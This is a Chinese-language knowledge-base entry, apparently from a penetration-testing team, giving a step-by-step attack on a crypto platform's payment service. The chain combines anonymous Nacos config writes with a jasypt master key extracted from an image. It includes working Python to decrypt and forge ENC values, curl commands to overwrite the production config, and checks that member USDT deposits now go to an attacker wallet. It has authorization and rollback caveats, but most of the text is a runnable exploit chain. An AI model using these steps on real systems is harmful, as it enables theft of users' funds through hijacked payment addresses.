# Nacos 匿名写 × 镜像硬编码 jasypt 主密钥 → 会员 USDT 充值收款地址劫持（端到端验证）

> 本条是 kb 39771（Nacos 匿名可写）与 kb 39818（镜像硬编码 jasypt 主密钥 → 离线解 ENC）的**组合用法**。
> 前两条各自只到「能改配置致 500」与「能解开密文」；本条给出**地址劫持真正落地**的完整步骤与判据。
> 特别注意：kb 39771 里「写明文 ≠ 换收款地址 / 地址劫持未成立」是**在未拿到 jasypt 主密钥时**的结论；一旦拿到主密钥，地址劫持成立（本条实测）。

## 0. 前置条件（缺一不可）
1. Nacos 8848 可达且 `/nacos/v1/console/server/state` 回 `auth_enabled=false`（零凭据可读可写，写面自证见 kb 39771）；
2. 业务配置里有形如 `sys.receive.usdt=ENC(base64…)` 的资金键，且该键被充值建单链路**实时消费**；
3. 已从业务镜像拿到 jasypt 主密钥 + 算法参数（ECR 拉层 / 解 BOOT-INF/lib/wallet-common-core → JasyptUtils 常量，见 kb 39818）；
4. 一个可登录的普通会员账号（token 常绑出口 IP；注册需过滑块）；
5. 一个验证者自控的 TRON 地址及私钥（**本地生成，不广播任何转账**）；
6. 明确授权 + 回滚预案。

## 1. 备份基线（回滚唯一锚点）
```bash
curl -s --noproxy '*' -D base.hdr -o base.yml \
  'http://<NACOS>:8848/nacos/v1/cs/configs?dataId=pay-service&group=<brand>-app&tenant=production'
grep -i -E 'content-md5|last-modified' base.hdr
wc -c base.yml           # 实测形态：2474B，正文含 sys.receive.usdt=ENC(/fJX…)
```
记下 `Content-MD5`（实测 `afbbc698526de061aa984e80acbb9bec`）与全文长度。回滚后必须与这两项逐字节一致。
> 内网无直连路由时从已控 Pod / 跳板用 `bash /dev/tcp` 或 perl `IO::Socket` 手搓 HTTP/1.0；本机有 TUN/系统代理一律 `--noproxy '*'`。

## 2. 离线解密基线 ENC
jasypt 1.9.3 `AES256TextEncryptor` 密文布局：`base64( salt[16] || IV[16] || AES-256-CBC(PKCS7) )`，密钥 = `PBKDF2-HMAC-SHA512(password, salt, 1000)` 取 32B。
```python
import base64, hashlib, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def jasypt_decrypt(enc_b64, password):
    ct = base64.b64decode(enc_b64)
    salt, iv, body = ct[:16], ct[16:32], ct[32:]
    key = hashlib.pbkdf2_hmac('sha512', password.encode(), salt, 1000, dklen=32)
    return unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(body), 16).decode()

if __name__ == '__main__':
    print(jasypt_decrypt(sys.argv[1], sys.argv[2]))   # 传 ENC() 内部 base64
```
```bash
python3 dec.py '<ENC_BODY>' '<REDACTED-JASYPT-KEY>'
```
**先做参数自证**：用 class 常量池里自带的样本密文解一次，得到可打印串才说明 salt/IV 布局、迭代轮数、算法取对，再去解真实配置。
产出形态（已脱敏）：
```json
[{"type":"MMS","walletType":"USDT","walletProto":"TRcontrol channel0","walletAddr":"<BASELINE-RECEIVE-ADDR>"},
 {"type":"MCH", "...":"...", "walletAddr":"<REDACTED-MCH-ADDR>"}]
```

## 3. 本地为攻击者地址生成合法 ENC（无需服务端配合）
```python
import base64, hashlib, os
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def jasypt_encrypt(plain, password):
    salt, iv = os.urandom(16), os.urandom(16)
    key = hashlib.pbkdf2_hmac('sha512', password.encode(), salt, 1000, dklen=32)
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plain.encode(), 16))
    return base64.b64encode(salt + iv + ct).decode()

# 明文 = 解密得到的原 JSON，仅把 type=MMS 的 walletAddr 换成验证者地址，MCH 条目原样保留
print('ENC(' + jasypt_encrypt(new_json_str, '<REDACTED-JASYPT-KEY>') + ')')
```
务必本地 round-trip 解回一次，确认明文逐字一致再写入。地址由攻击者私钥派生后自查一致。

## 4. 整份配置匿名回写（只改一个键）
```bash
# 以 base.yml 为底，仅把 sys.receive.usdt 的 ENC(...) 替换为第 3 步产物，其余逐字节不动 → mutated.yml
curl -s --noproxy '*' -o /dev/null -w 'POST -> %{http_code}\n' \
  -X POST 'http://<NACOS>:8848/nacos/v1/cs/configs' \
  --data-urlencode 'dataId=pay-service' \
  --data-urlencode 'group=<brand>-app' \
  --data 'type=yaml' \
  --data-urlencode 'tenant=production' \
  --data-urlencode 'content@mutated.yml'
# 期望 200 + 正文 true
```
**关键坑：写后立即 GET 仍返回旧值**（各副本缓存，实测十余秒）。必须轮询到回读 `Content-MD5` 变为新值（实测 `2fb4e7de0949164db261eff205d1a9a0`，`Last-Modified` 同步前进）再打业务面，否则会把「还没生效」误判成「不成立」。

## 5. 验证（两条独立判据 + 持久化回读）
业务口在 `/svc` 加密信封后（ECDH-P256 + HKDF + AES-256-GCM），直接 curl 不通，需用现成信封客户端（同系见 kb 39499 的 api988.js，改 HOST 即可）。

```http
POST /svc/<encrypted-path>/api/v1/mms/front/usdt/recharge
Authorization: Bearer <member token>
Content-Type: application/json

{"usdtType":"TRcontrol channel0","rate":6.64,"amount":"167.43"}
```
- 判据 1（响应态）：`200 {"code":0,"data":{"walletAddr":"<ATTACKER-ADDR>","amount":1111.74,"orderNo":"RO…"}}`
- 判据 2（落库态，防「仅响应层篡改」误判）：
```http
POST /svc/<encrypted-path>/api/v1/mms/front/usdt/orders
Authorization: Bearer <member token>
{"page":1,"limit":3,"tradeType":1}
```
新订单 `receiveAddr` = 攻击者地址；同账号**历史订单仍是基线地址** —— 这一对比同时排除了「账号/环境串味」。
> 若第 2 条判据拿不到（订单表回读不到新单），只能主张响应层地址被替换，不要写「已落库」。

## 6. 回滚并逐字节核对
```bash
curl -s --noproxy '*' -X POST 'http://<NACOS>:8848/nacos/v1/cs/configs' \
  --data-urlencode 'dataId=pay-service' --data-urlencode 'group=<brand>-app' \
  --data 'type=yaml' --data-urlencode 'tenant=production' \
  --data-urlencode 'content@base.yml'
# 期望 200 true；回读 Content-MD5 必须 == 第 1 步基线值
```
回滚后再建单一次，`walletAddr` 应恢复基线地址 → **三态严格二分**（基线 → 攻击者 → 基线）成立，才能排除「地址本来就随机/轮换」的解释。
最终复读配置长度与 MD5 均与基线一致，确认无残留。

## 7. 判读与定级
成立（全部满足）：
- POST 200 `true`，回读 Content-MD5 由基线变为新值；
- 建单响应 `walletAddr` 变为攻击者地址；
- 订单表 `receiveAddr` 落库为攻击者地址，历史单不变；
- 回滚后 MD5 逐字节还原、建单地址复原。

定级：可让任意用户在窗口期内把 USDT 打给攻击者 → **critical（资金面数据完整性/机密性双失，C:H/I:H）**。
对外表述写「非预期获取资金配置写权限，可将会员充值收款地址导向攻击者地址」，**不要**写「已窃取资金」——本轮未做链上转账，「可提走」未验证。

## 8. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| POST 200 但业务地址不变，回读仍是旧 MD5 | 副本缓存未过期（等 10~20s 轮询） / dataId、group、tenant 三者有错 |
| 业务建单返回 500「系统繁忙」 | ENC 不可解（算法/迭代/IV 参数与镜像版本不符），等同于 kb 39771 的破坏性场景 |
| 离线解密 BadPadding / 乱码 | 主密钥错，或 jasypt 版本语义错（1.9.2 默认 PBEWithMD5AndDES，1.9.3 才是 PBEWITHHMACSHA512ANDAES_256） |
| 解别家品牌 ENC 全 BadPadding | 各品牌/租户独立口令，必须从对应镜像重新取常量 |
| 写入成功但拿不到订单回读 | 用了别的账号/查了旧单；或订单服务读的是另一份配置 |
| GET 配置 401/403 + HTML | 已开 auth 或被反代拦，本条不适用 |

## 9. 纪律
- 只在自己的授权范围内执行；写入前必须有字节级备份，回滚后必须核对 Content-MD5。
- 不要向攻击者地址做任何真实转账/归集，不要尝试提走资金。
- 窗口尽量短（秒级到分钟级），平台可能监控配置变更并自动回滚；发现被自动回滚不要重复写，直接记录证据收尾。